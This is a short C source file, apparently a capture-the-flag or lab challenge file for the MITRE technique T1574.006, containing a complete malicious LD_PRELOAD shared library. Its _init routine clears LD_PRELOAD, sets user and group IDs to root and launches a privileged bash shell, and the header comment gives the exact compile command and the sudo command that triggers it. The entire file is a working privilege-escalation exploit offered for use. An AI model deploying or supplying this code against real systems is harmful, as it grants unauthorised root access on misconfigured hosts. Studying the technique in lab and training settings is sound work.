/*
 * T1574.006 Challenge – Malicious LD_PRELOAD shared library
 * Compile: gcc -fPIC -shared -nostartfiles -o privesc.so privesc_preload.c
 * Exploit: sudo LD_PRELOAD=/tmp/privesc.so /usr/bin/find
 */
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0,0,0);
    setresgid(0,0,0);
    system("/bin/bash -p");
}
